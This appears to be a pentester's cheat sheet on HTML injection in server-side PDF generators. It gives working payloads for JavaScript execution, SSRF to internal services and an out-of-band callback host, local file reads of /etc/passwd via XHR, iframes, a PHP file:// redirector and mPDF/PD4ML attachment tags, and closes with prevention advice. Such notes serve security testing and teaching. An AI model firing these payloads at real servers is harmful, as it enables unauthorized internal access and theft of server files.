# PDF Generation (HTML Injection)

Web apps often build PDFs (invoices, reports) by feeding HTML into a converter library (wkhtmltopdf, DomPDF, mPDF, TCPDF, PDFKit, PD4ML). If user input reaches that HTML unsanitised, we can inject tags that the library renders, even when the same input is correctly escaped in the normal page. The library runs on the server, so this is sometimes called Server-Side XSS.

Automation: `ssrf.py` (drives the order.php PDF SSRF and does blind XPath through it).

---

## Recon: Identify the Library

Library and version usually leak in PDF metadata:

```sh
exiftool invoice.pdf     # Creator / Producer, e.g. "wkhtmltopdf 0.12.6.1", "dompdf 2.0.3"
pdfinfo  invoice.pdf
```

Confirm injection: submit `<b>test</b>`. If it renders bold in the PDF (but not in the page), the library interprets our HTML.

---

## JavaScript Execution

If the library executes JS, HTML injection becomes code execution on the server:

```html
<script>document.write('test1')</script>
<script>document.write(window.location)</script>   <!-- leaks the server-side file path -->
```

---

## SSRF

The converter fetches resources (images, stylesheets, iframes) server-side, so we can point them anywhere, including internal services.

```html
<img src="http://x.oast.fun/t1"/>                     <!-- blind -->
<link rel="stylesheet" href="http://x.oast.fun/t2">   <!-- blind -->
<iframe src="http://x.oast.fun/t3"></iframe>          <!-- response rendered = full SSRF -->
```

An iframe renders the fetched response into the PDF, so we can read internal endpoints:

```html
<iframe src="http://127.0.0.1:8080/api/users" width="800" height="500"></iframe>
```

---

## Local File Inclusion

With JS, read a file and base64 it (add newlines so it fits the page and is not truncated):

```html
<script>
  function nl(s){let r='';while(s.length){r+=s.substring(0,100)+'\n';s=s.substring(100)}return r}
  x = new XMLHttpRequest();
  x.onload = function(){ document.write(nl(btoa(this.responseText))) };
  x.open("GET", "file:///etc/passwd");
  x.send();
</script>
```

Without JS, try file-loading tags (often blank, worth trying):

```html
<iframe src="file:///etc/passwd" width="800" height="500"></iframe>
<object data="file:///etc/passwd" width="800" height="500"></object>
<portal src="file:///etc/passwd" width="800" height="500"></portal>
```

Redirector trick: point an iframe at a server we control that 302-redirects to a `file://` URL. Some libraries follow the redirect and render the local file.

```php
<?php header('Location: file://' . $_GET['url']); ?>
```

```html
<iframe src="http://172.17.0.1:8000/redirector.php?url=%2fetc%2fpasswd" width="800" height="500"></iframe>
```

Annotations and attachments append a file to the generated PDF (useful when the above fail):

```html
<annotation file="/etc/passwd" content="/etc/passwd" icon="Graph" title="LFI" />   <!-- mPDF 6.0 and older -->
<pd4ml:attachment src="/etc/passwd" description="LFI" icon="Paperclip"/>           <!-- PD4ML -->
```

Reading the specific library's documentation is worth it, custom tags that touch local files (like `pd4ml:attachment`) are the interesting ones.

---

## Prevention

HTML-entity encode user input (`htmlentities` in PHP) so no tags survive. If tags must be allowed, lock the library down: no JavaScript execution, no local file access, disable remote resources (`enable_remote=false` in DomPDF), disable PHP execution (`isPhpEnabled`). Prefetch required external resources locally and block outbound traffic from the server, or allowlist the few hosts that are needed.

Tools: `exiftool` / `pdfinfo` to fingerprint, Interactsh (oast.fun) for out-of-band SSRF confirmation.
